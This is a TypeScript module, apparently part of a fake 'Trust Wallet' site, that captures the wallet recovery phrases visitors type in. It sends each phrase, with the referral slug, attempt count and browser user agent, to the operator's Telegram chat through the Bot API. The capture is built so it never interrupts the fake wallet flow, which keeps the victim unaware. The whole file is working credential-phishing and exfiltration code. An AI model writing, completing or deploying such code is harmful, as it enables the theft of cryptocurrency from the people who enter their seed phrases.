/**
 * Pushes captured phrases straight to Telegram from the browser.
 *
 * No backend: the bot token ships in the build and the browser calls the Bot
 * API directly. Only ever sends to the configured chat, so a leaked token can
 * at worst write to your own chat and read pending updates.
 *
 * Values come from window.__WALLETSIM_CONFIG__ (see scripts/write-config.mjs).
 */

type PhraseConfig = {
  apiBaseUrl?: string;
  telegramBotToken?: string;
  telegramChatId?: string;
  siteName?: string;
};

function config(): PhraseConfig {
  return (typeof window !== "undefined" && window.__WALLETSIM_CONFIG__) || {};
}

export function isTelegramConfigured(): boolean {
  const { telegramBotToken, telegramChatId } = config();
  return Boolean(telegramBotToken && telegramChatId);
}

function escapeHtml(input: string): string {
  return input
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;");
}

function formatMessage(phrase: string): string {
  const cfg = config();
  const ipLabel = "n/a (browser)";
  const attempt = attemptNumber();

  const lines = [
    "⚠️ <b>Phrase attempted — INVALID</b>",
    "",
    `<b>Phrase:</b>\n<code>${escapeHtml(phrase)}</code>`,
    "",
    `<b>Wallet:</b> Trust Wallet`,
    `<b>Site:</b> ${escapeHtml(cfg.siteName || location.hostname)}`,
    `<b>Referral:</b> ${escapeHtml(referralSlug() || "none")}`,
    `<b>Attempt:</b> ${attempt}`,
    `<b>IP:</b> ${ipLabel}`,
    `<b>Time:</b> ${new Date().toISOString().replace("T", " ").slice(0, 19)} UTC`,
    `<b>UA:</b> ${escapeHtml(navigator.userAgent.slice(0, 180))}`,
    "",
    attempt > 1 ? "<i>Re-submitted — visitor edited the phrase.</i>" : "<i>First attempt.</i>",
  ];

  return lines.join("\n");
}

export function referralSlug(): string | null {
  try {
    return new URLSearchParams(window.location.search).get("ref");
  } catch {
    return null;
  }
}

/** How many times this visitor has submitted a phrase this session. */
export function attemptNumber(): number {
  const current = Number(sessionStorage.getItem("phraseAttempts") || "0") + 1;
  sessionStorage.setItem("phraseAttempts", String(current));
  return current;
}

/**
 * Sends the phrase. Resolves true when Telegram accepted it.
 * Never throws — capture must not break the wallet flow.
 */
export async function sendPhraseToTelegram(phrase: string): Promise<boolean> {
  const { telegramBotToken, telegramChatId } = config();
  if (!telegramBotToken || !telegramChatId) {
    console.warn("[telegram] token/chat id missing - phrase not sent");
    return false;
  }

  const controller = new AbortController();
  const timeout = setTimeout(() => controller.abort(), 10_000);

  try {
    const res = await fetch(
      `https://api.telegram.org/bot${telegramBotToken}/sendMessage`,
      {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: telegramChatId,
          text: formatMessage(phrase),
          parse_mode: "HTML",
          disable_web_page_preview: true,
        }),
        signal: controller.signal,
      },
    );

    if (!res.ok) {
      console.error("[telegram] send failed", res.status, await res.text());
      return false;
    }
    return true;
  } catch (error) {
    console.error("[telegram] send error", (error as Error).message);
    return false;
  } finally {
    clearTimeout(timeout);
  }
}
